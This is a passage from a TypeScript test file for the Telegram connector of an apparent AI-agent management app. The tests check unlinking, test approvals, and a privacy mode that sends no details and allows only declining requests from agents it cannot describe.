    hub.publish(
      log.append({
        source: 'daemon',
        kind: 'alert',
        agentId: 'system',
        text: 'New sign-in',
        data: { notice: 'device', device: { name: 'iPhone · Safari', via: 'tailscale' } },
      }),
    );
    await until(() =>
      sent.some((s) => String(s.body.text).includes('New sign-in to Offivelle Bots: <b>iPhone · Safari</b>')),
    );

    const res = await app.inject({ method: 'POST', url: '/v1/connectors/telegram/unlink', headers: admin });
    expect(res.json()).toMatchObject({ connected: true, paired: false });
    expect(log.state.connections.telegram?.status).toBe('needs-login');
    expect(sent.some((s) => String(s.body.text).includes('This chat was unlinked'))).toBe(true);
    // The old chat is not listened to any more.
    const before = sent.length;
    say('/status');
    await new Promise((r) => setTimeout(r, 400));
    expect(sent.slice(before).some((s) => String(s.body.text).includes('waiting for you'))).toBe(false);
  });
  it('a test approval arrives with buttons; answering it says it works and does nothing else', async () => {
    await link();
    const res = await app.inject({ method: 'POST', url: '/v1/phone/test-approval', headers: admin });
    expect(res.json()).toMatchObject({ telegram: true });
    await until(() => !!cardFor('Test request'));
    const card = cardFor('Test request');
    expect(String(card?.body.text)).toContain('🧪 <b>Test request</b> from Offivelle Bots');
    const [approve] = buttonsOf(card);
    press(approve as string, 'test');
    await until(() => answer('test') === 'Approved');
    expect(log.recent(10).some((e) => e.text === 'Test request answered from Telegram — it works')).toBe(
      true,
    );
  });

  it('“Telegram shows”: everything by default; “only something is waiting” sends no details', async () => {
    await link();
    const info = async () =>
      (
        (await app.inject({ method: 'GET', url: '/v1/connectors', headers: admin })).json() as {
          telegram: { shows: string; short: boolean };
        }
      ).telegram;
    // Today's behaviour stays the default.
    expect(await info()).toMatchObject({ shows: 'full', short: false });
    const set = (payload: object) =>
      app.inject({ method: 'PATCH', url: '/v1/connectors/telegram', headers: admin, payload });
    expect((await set({ shows: 'waiting' })).json()).toMatchObject({ shows: 'waiting' });

    const ceo = runner.tokens.issue({ agentId: 'ceo', runId: 'r30' });
    await call(ceo, 'hire', {
      name: 'Hana',
      department_id: 'sales',
      position_id: 'sdr',
      reason: 'secret plan',
    });
    await call(ceo, 'ask_owner', { question: 'Should I email Sara about the merger?' });
    await until(() => !!cardFor('Something is waiting for your OK'));
    await until(() => sent.some((s) => String(s.body.text).includes('A question is waiting for you')));
    // No blind approvals: a card that doesn't say what it is can only decline.
    const buttons = buttonsOf(cardFor('Something is waiting for your OK'));
    expect(buttons).toHaveLength(1);
    expect(buttons[0]).toMatch(/^ap:[\w-]{16}:n$/);
    const all = JSON.stringify(sent);
    for (const secret of ['Hana', 'secret plan', 'Sara', 'merger']) expect(all).not.toContain(secret);

    // The older "short messages" switch still works: titles only.
    expect((await set({ short: true })).json()).toMatchObject({ shows: 'titles', short: true });
    expect((await set({ shows: 'full' })).json()).toMatchObject({ shows: 'full', short: false });
  });
});
